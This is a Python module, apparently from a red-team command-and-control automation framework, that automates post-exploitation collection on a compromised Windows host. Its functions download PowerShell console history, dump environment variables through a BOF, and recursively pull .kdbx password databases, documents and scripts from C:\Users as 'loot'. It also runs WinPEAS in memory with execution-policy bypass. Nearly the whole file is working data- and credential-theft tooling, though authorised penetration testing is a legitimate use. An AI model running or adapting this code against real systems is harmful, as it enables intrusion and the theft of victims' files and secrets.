"""
Discovery operations: PS history, environment variables, user file collection,
root directory listing, WinPEAS enumeration.

Each public function is a standalone entry point callable from action_runner
via python_module command type: collection.collect_ps_history, etc.
"""

import os
from pathlib import Path

from .base import BaseOperation, save_loot_file, extract_download_data
from .armory import get_script_path

COLLECT_EXTENSIONS = {
    ".txt", ".pdf", ".xls", ".xlsx", ".doc", ".docx",
    ".kdbx", ".ps1", ".zip",
}

SKIP_FILENAMES = {"desktop.ini"}


async def collect_ps_history(op_id: str, session_id: str, params: dict):
    """Download PowerShell ConsoleHost_history.txt.

    Uses the session's Username property to build the default path.
    If that fails, falls back to querying (Get-PSReadlineOption).HistorySavePath.
    """
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    # Extract the bare username from DOMAIN\user or user format
    raw_username = session.username or ""
    username = raw_username.split("\\")[-1] if "\\" in raw_username else raw_username

    if not username:
        op.log("Could not determine username from session, skipping PS history", level="warn")
        return

    default_path = (
        f"C:\\Users\\{username}\\AppData\\Roaming\\Microsoft\\"
        f"Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"
    )

    # Attempt 1: download from default path
    try:
        op.log_cmd("download", default_path)
        dl = await session.download(default_path)
        raw = extract_download_data(dl)
        if raw:
            local = save_loot_file(op.op_id, op.session_id, "ConsoleHost_history.txt", raw)
            op.store_loot(
                "ps_history",
                "ConsoleHost_history.txt",
                file_path=local,
                remote_path=default_path,
                size_bytes=len(raw),
            )
            op.log(f"PS history collected ({len(raw)} bytes)")
            return
    except Exception:
        op.log("Default PS history path failed, trying PSReadlineOption fallback...", level="warn")

    # Attempt 2: query the actual path via PowerShell
    try:
        ps_cmd = "(Get-PSReadlineOption).HistorySavePath"
        op.log_cmd("execute", "powershell.exe", ["-EP", "Bypass", "-Command", ps_cmd])
        result = await session.execute(
            "powershell.exe", ["-ExecutionPolicy", "Bypass", "-Command", ps_cmd], output=True
        )
        alt_path = result.Stdout.decode("utf-8", errors="replace").strip() if result.Stdout else ""

        if not alt_path or not alt_path.endswith(".txt"):
            op.log("PSReadlineOption returned no valid path", level="warn")
            return

        op.log_cmd("download", alt_path)
        dl = await session.download(alt_path)
        raw = extract_download_data(dl)
        if raw:
            local = save_loot_file(op.op_id, op.session_id, "ConsoleHost_history.txt", raw)
            op.store_loot(
                "ps_history",
                "ConsoleHost_history.txt",
                file_path=local,
                remote_path=alt_path,
                size_bytes=len(raw),
            )
            op.log(f"PS history collected from fallback path ({len(raw)} bytes)")
        else:
            op.log("PS history file empty or not found at fallback path", level="warn")
    except Exception as e:
        op.log(f"PS history collection failed: {e}", level="warn")


async def collect_env_vars(op_id: str, session_id: str, params: dict):
    """Collect environment variables via sa-env BOF or GetEnv RPC fallback."""
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    # Try sa-env BOF first
    try:
        from .bof import call_bof, get_bof_path

        bof_path = get_bof_path("sa-env", session.arch)
        if bof_path:

            op.log("[*] call_extension -- sa-env (via coff-loader)")
            bof_data = bof_path.read_bytes()
            result = await call_bof(session, bof_data, entrypoint="go")

            if result.Response and result.Response.Err:
                op.log(f"sa-env BOF error: {result.Response.Err}", level="error")
                return

            output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
            if output.strip():
                local = save_loot_file(op.op_id, op.session_id, "environment_variables.txt", output.encode())
                op.store_loot(
                    "env_vars",
                    "environment_variables.txt",
                    file_path=local,
                    description="Environment variables (sa-env BOF)",
                    size_bytes=len(output),
                )
                op.log(f"Environment variables collected ({len(output)} bytes)")
                return
            op.log("sa-env BOF returned no output, falling back to GetEnv RPC", level="warn")
    except FileNotFoundError as e:
        op.log(f"BOF unavailable ({e}), falling back to GetEnv RPC", level="debug")
    except Exception as e:
        op.log(f"sa-env BOF failed ({e}), falling back to GetEnv RPC", level="warn")

    # Fallback: native GetEnv RPC
    try:
        op.log("[*] get_env -- (all)")
        result = await session.get_env("")

        if result.Response and result.Response.Err:
            op.log(f"get_env error: {result.Response.Err}", level="error")
            return

        if not result.Variables:
            op.log("get_env returned no variables", level="warn")
            return

        output = "\n".join(f"{v.Key}={v.Value}" for v in result.Variables)
        local = save_loot_file(op.op_id, op.session_id, "environment_variables.txt", output.encode())
        op.store_loot(
            "env_vars",
            "environment_variables.txt",
            file_path=local,
            description="Environment variables (GetEnv RPC)",
            size_bytes=len(output),
        )
        op.log(f"Environment variables collected ({len(output)} bytes)")
    except Exception as e:
        op.log(f"get_env failed: {e}", level="error")


async def collect_user_files(op_id: str, session_id: str, params: dict):
    """Recursively find and download interesting files from user directories."""
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    max_size = int(params.get("max_file_size_mb", 10)) * 1024 * 1024
    search_paths = ["C:\\Users"]

    for search_path in search_paths:
        try:
            await _recursive_collect(session, op, search_path, max_size, depth=0, max_depth=5)
        except Exception as e:
            op.log(f"Error scanning {search_path}: {e}", level="warn")

    op.log("User file collection completed")


async def _recursive_collect(session, op, path: str, max_size: int, depth: int, max_depth: int):
    """Recursively list directories and download matching files."""
    if depth > max_depth:
        return

    try:
        if depth == 0:
            op.log_cmd("ls", path)
        ls_result = await session.ls(path)
    except Exception:
        return

    if not ls_result or not ls_result.Files:
        return

    for entry in ls_result.Files:
        if entry.IsDir:
            if entry.Name in (".", "..", "AppData"):
                continue
            child_path = f"{path}\\{entry.Name}"
            await _recursive_collect(session, op, child_path, max_size, depth + 1, max_depth)
        else:
            if entry.Name in SKIP_FILENAMES:
                continue
            ext = os.path.splitext(entry.Name)[1].lower()
            if ext in COLLECT_EXTENSIONS and entry.Size <= max_size:
                remote_full = f"{path}\\{entry.Name}"
                try:
                    op.log_cmd("download", remote_full)
                    dl = await session.download(remote_full)
                    raw = extract_download_data(dl)
                    if raw:
                        local = save_loot_file(op.op_id, op.session_id, entry.Name, raw)
                        op.store_loot(
                            "file",
                            entry.Name,
                            file_path=local,
                            remote_path=remote_full,
                            size_bytes=len(raw),
                        )
                        op.log(f"Downloaded: {remote_full} ({len(raw)} bytes)")
                except Exception as e:
                    op.log(f"Failed to download {remote_full}: {e}", level="warn")


async def collect_root_listing(op_id: str, session_id: str, params: dict):
    """Collect root directory listing."""
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    try:
        op.log_cmd("ls", "C:\\")
        ls_result = await session.ls("C:\\")
        if ls_result and ls_result.Files:
            listing = "\n".join(
                f"{'[DIR] ' if f.IsDir else '      '}{f.Name}" for f in ls_result.Files
            )
            op.store_loot(
                "enumeration",
                "root_directory.txt",
                content=listing,
                description="C:\\ directory listing",
            )
            op.log("Root directory listing collected")
    except Exception as e:
        op.log(f"Root listing failed: {e}", level="warn")


async def run_winpeas(op_id: str, session_id: str, params: dict):
    """Execute WinPEAS via execute-assembly or execute-shellcode.

    Parameters (from action template):
        exec_method: "execute-assembly" or "execute-shellcode"
        arguments: Space-separated WinPEAS arguments (e.g. "all")
        filepath: Full path to the WinPEAS binary/shellcode on the operator machine
    """
    op = BaseOperation(op_id, session_id, action_id=params.get("_action_id"))
    session = await op.get_session()

    exec_method = params.get("exec_method", "execute-assembly")
    arguments = params.get("arguments", "all").strip()
    filepath = params.get("filepath", "").strip()

    # Resolve binary path
    if filepath:
        winpeas_path = Path(filepath)
    else:
        winpeas_path = get_script_path("WinPEAS")

    if not winpeas_path.exists():
        op.log(f"WinPEAS not found at {winpeas_path} — set path in Settings > Scripts Directory", level="error")
        return

    agent_data = winpeas_path.read_bytes()
    op.log(f"Loaded WinPEAS ({len(agent_data)} bytes) from {winpeas_path.name}")

    try:
        if exec_method == "execute-assembly":
            op.log(f"[*] execute-assembly -- {winpeas_path.name} {arguments}")
            result = await session.execute_assembly(
                assembly=agent_data,
                arguments=arguments,
                process="",
                is_dll=False,
                arch="x64",
                class_name="",
                method="",
                app_domain="",
            )
            output = result.Output.decode("utf-8", errors="replace") if result.Output else ""

        elif exec_method == "execute-shellcode":
            op.log(f"[*] execute-shellcode -- {winpeas_path.name}")
            await session.execute_shellcode(
                data=agent_data,
                rwx=False,
                pid=0,
            )
            op.log("WinPEAS launched via execute-shellcode (output not captured)")
            return

        else:
            op.log(f"Unknown execution method: {exec_method}", level="error")
            return

        if output:
            local = save_loot_file(op.op_id, op.session_id, "winpeas_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                "WinPEAS Results",
                file_path=local,
                description="WinPEAS enumeration output",
                size_bytes=len(output),
            )
            op.log(f"WinPEAS output collected ({len(output)} bytes)")
        else:
            op.log("WinPEAS produced no output", level="warn")
    except Exception as e:
        op.log(f"WinPEAS execution failed: {e}", level="error")
